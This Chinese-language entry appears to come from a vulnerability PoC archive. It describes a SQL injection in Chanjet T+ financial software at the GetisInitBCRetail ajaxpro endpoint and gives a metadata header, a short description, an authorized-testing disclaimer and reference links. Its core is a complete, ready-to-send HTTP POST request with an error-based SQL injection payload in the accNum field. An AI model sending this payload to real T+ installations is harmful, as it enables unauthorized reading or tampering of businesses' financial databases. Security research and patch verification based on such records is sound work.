---
title: 畅捷通T+ GetisInitBCRetail /tplus/ajaxpro/Ufida.T.SM.UIP.Tool.AccountClearControler,Ufida.T.SM.UIP.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,HW-2025
vendor: 用友
product: 畅捷通T+
published: '2025-07-04'
poc: Public
language: http
source: https://gobysec.net/updates#ChangjieTong
biupoc_url: https://poc.biu.life/ti/KqyR-JCzg_uZuL_ADVbqgLjCB3t0dUvK76MAmOttQ5Q0qXTs5VSjV7xcsdGBxCupH3u6C41EzoAVQ3PNNBkM9oLLJ2qw8PDmSRTSHb98E92hMRFrGdlaw0MEpHLaFmBH-yWD-djDC9O-bJYnxEL-4EI3CAhMYolfQWLE0Ono9_zvLo-NegqsEQ
references:
- https://www.cnblogs.com/0day-li/p/19007070
- https://zhi.oscs1024.com/43497.html
- https://nosec.org/m/share/5889.html
- https://www.ihonker.com/thread-34095-1-1.html
- https://blog.nsfocus.net/t-sql/
- https://zhuanlan.zhihu.com/p/636981077
- https://bbs.chaitin.cn/topic/506
- https://www.secrss.com/articles/55577
- https://www.cnblogs.com/pursue-security/p/17684691.html
- https://avd.aliyun.com/detail?id=AVD-2024-1729936
---

# 畅捷通T+ GetisInitBCRetail /tplus/ajaxpro/Ufida.T.SM.UIP.Tool.AccountClearControler,Ufida.T.SM.UIP.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KqyR-JCzg_uZuL_ADVbqgLjCB3t0dUvK76MAmOttQ5Q0qXTs5VSjV7xcsdGBxCupH3u6C41EzoAVQ3PNNBkM9oLLJ2qw8PDmSRTSHb98E92hMRFrGdlaw0MEpHLaFmBH-yWD-djDC9O-bJYnxEL-4EI3CAhMYolfQWLE0Ono9_zvLo-NegqsEQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,HW-2025
- **影响产品**：畅捷通T+
- **收录日期**：2025-07-04
- **PoC 状态**：Public

## 描述

畅捷通T+是一款面向中小企业的财务管理软件，提供财务、业务一体化的管理功能。其 GetisInitBCRetail 接口存在SQL注入漏洞，攻击者可以通过构造恶意的SQL语句，未经授权访问或篡改数据库中的敏感数据，可能导致数据泄露或系统被破坏。

## PoC

```http
POST /tplus/ajaxpro/Ufida.T.SM.UIP.Tool.AccountClearControler,Ufida.T.SM.UIP.ashx?method=GetisInitBCRetail HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
Connection: close
Content-Length: 210
Content-Type: application/json
Accept-Encoding: gzip

{"accNum":"1' AND 5227 IN (SELECT (CHAR(113)+CHAR(118)+CHAR(112)+CHAR(120)+CHAR(113)+(SELECT (CASE WHEN (5227=5227) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(112)+CHAR(107)+CHAR(120)+CHAR(113)))-- NCab"}
```

独立文件：[`pocs/2025/2025_畅捷通t-getisinitbcretail-tplus-ajaxpro-ufida-t-sm-uip-tool-accountclearcontroler-ufida-t-sm.http`](../../pocs/2025/2025_畅捷通t-getisinitbcretail-tplus-ajaxpro-ufida-t-sm-uip-tool-accountclearcontroler-ufida-t-sm.http)


## 参考链接

- 来源：https://gobysec.net/updates#ChangjieTong
- https://www.cnblogs.com/0day-li/p/19007070
- https://zhi.oscs1024.com/43497.html
- https://nosec.org/m/share/5889.html
- https://www.ihonker.com/thread-34095-1-1.html
- https://blog.nsfocus.net/t-sql/
- https://zhuanlan.zhihu.com/p/636981077
- https://bbs.chaitin.cn/topic/506
- https://www.secrss.com/articles/55577
- https://www.cnblogs.com/pursue-security/p/17684691.html
- https://avd.aliyun.com/detail?id=AVD-2024-1729936
